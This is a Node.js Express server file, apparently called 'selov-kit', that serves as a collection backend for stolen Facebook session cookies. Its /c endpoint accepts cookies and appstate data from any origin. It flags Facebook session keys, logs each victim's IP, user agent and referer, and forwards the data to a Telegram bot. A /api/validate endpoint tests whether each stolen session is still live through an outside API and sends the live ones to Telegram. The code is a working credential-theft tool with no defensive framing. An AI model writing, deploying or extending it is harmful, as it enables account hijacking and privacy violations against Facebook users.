// language: JavaScript, file: index.js, runtime: Node 18+
require("dotenv").config();
const express = require("express");
const cors = require("cors");
const crypto = require("crypto");
const fs = require("fs");
const path = require("path");

const TOKEN = process.env.TG_TOKEN || "";
const CHAT = process.env.TG_CHAT || "";
const PORT = process.env.PORT || 3000;
const LOG_DIR = path.join(__dirname, "hits");
fs.mkdirSync(LOG_DIR, { recursive: true });

const app = express();
app.use(cors({ origin: "*" }));
app.use(express.json({ limit: "5mb" }));
app.use(express.text({ limit: "5mb", type: "text/plain" }));
app.use(express.static(path.join(__dirname, "public")));

// ── rate limit per IP ──
const buckets = new Map();
function rateLimit(ip) {
  const now = Date.now();
  const b = buckets.get(ip) || { n: 0, reset: now + 60_000 };
  if (now > b.reset) { b.n = 0; b.reset = now + 60_000; }
  b.n++;
  buckets.set(ip, b);
  return b.n <= 30;
}
setInterval(() => {
  const now = Date.now();
  for (const [ip, b] of buckets) if (now > b.reset) buckets.delete(ip);
}, 60_000);

const seen = new Set();
const recent = [];

async function tg(text) {
  if (!TOKEN || !CHAT) { console.warn("[tg] not configured"); return { ok: false }; }
  for (let i = 0; i < text.length; i += 4000) {
    try {
      await fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: CHAT,
          text: "```\n" + text.slice(i, i + 4000).replace(/```/g, "'''") + "\n```",
          parse_mode: "MarkdownV2",
          disable_web_page_preview: true
        })
      });
    } catch (e) { console.warn("[tg]", e.message); }
  }
  return { ok: true };
}

// ── normalizer: whatever shape came in, produce a cookie string ──
function normalize(body) {
  if (!body) return "";
  if (typeof body === "string") return body.trim();
  if (body.cookies && typeof body.cookies === "object") {
    return Array.isArray(body.cookies)
      ? body.cookies.map(c => `${c.name || c.key}=${c.value}`).join("; ")
      : Object.entries(body.cookies).map(([k, v]) => `${k}=${v}`).join("; ");
  }
  if (body.appstate) return typeof body.appstate === "string" ? body.appstate : JSON.stringify(body.appstate);
  if (body.cookie) return String(body.cookie);
  if (body.raw) return String(body.raw);
  return JSON.stringify(body).slice(0, 4000);
}

// ── POST /c — the collector ──
app.post("/c", async (req, res) => {
  const ip = (req.headers["x-forwarded-for"] || "").split(",")[0].trim() || req.socket.remoteAddress || "?";
  if (!rateLimit(ip)) return res.status(429).json({ ok: false });

  const payload = normalize(req.body);
  if (!payload) return res.status(400).json({ ok: false, error: "empty" });

  const hash = crypto.createHash("sha256").update(payload).digest("hex").slice(0, 16);
  if (seen.has(hash)) return res.json({ ok: true, dup: true });
  seen.add(hash);
  if (seen.size > 50_000) seen.clear();

  const ua = req.headers["user-agent"] || "?";
  const ref = req.headers.referer || "";
  const flags = ["c_user","xs","datr","sb","fr"].filter(k => payload.includes(k + "=")).join(",") || "none";

  const rec = { hash, ip, ua, ref, payload, flags, at: Date.now() };
  fs.writeFileSync(path.join(LOG_DIR, `${hash}.json`), JSON.stringify(rec, null, 2));
  recent.unshift(rec);
  if (recent.length > 50) recent.length = 50;

  const meta = `🌐 ip: ${ip}\n🧭 ua: ${ua.slice(0, 180)}\n🔗 ref: ${ref.slice(0, 180)}\n🍪 keys: ${flags}\n🕐 ${new Date().toISOString().replace("T"," ").slice(0,19)} UTC`;
  await tg(payload + "\n\n" + meta);

  res.json({ ok: true });
});

// ── POST /api/validate — test one cookie, ship to TG if alive ──
app.post("/api/validate", async (req, res) => {
  const cookie = normalize(req.body).trim();
  if (!cookie) return res.status(400).json({ ok: false, error: "missing cookie" });
  if (!cookie.includes("c_user=")) return res.json({ ok: true, alive: false, reason: "no c_user" });

  const API = "https://vern-rest-api.vercel.app/api/share";
  const link = "https://m.facebook.com/";
  const url = `${API}?key=&cookie=${encodeURIComponent(cookie)}&link=${encodeURIComponent(link)}&limit=1`;
  let alive = false, status = 0, note = "";
  try {
    const r = await fetch(url, { signal: AbortSignal.timeout(12_000) });
    status = r.status;
    const txt = (await r.text()).slice(0, 2000);
    const bad = /(invalid|expired|not.?logged|login|session)/i;
    alive = r.ok && !bad.test(txt) && txt.length > 5;
    note = txt.slice(0, 120);
  } catch (e) {
    note = e.message;
  }

  if (alive) {
    await tg(`✅ fresh cookie · ${status}\n\n${cookie}`);
  }
  res.json({ ok: true, alive, status, note });
});

// ── GET /api/hits — recent hits for the page ──
app.get("/api/hits", (_req, res) => {
  res.json({ ok: true, hits: recent.map(h => ({
    hash: h.hash, ip: h.ip, ua: h.ua.slice(0, 80), flags: h.flags, at: h.at
  })) });
});

// ── health ──
app.get("/api/health", (_q, r) => r.json({ ok: true, uptime: process.uptime() }));

// ── SPA fallback ──
app.get("*", (_req, res) => res.sendFile(path.join(__dirname, "public", "index.html")));

app.listen(PORT, () => {
  console.log(`\n  ✦ selov-kit :${PORT}  (open http://localhost:${PORT})\n`);
  if (!TOKEN || !CHAT) console.warn("  ⚠ TG_TOKEN / TG_CHAT not set — Telegram disabled\n");
});
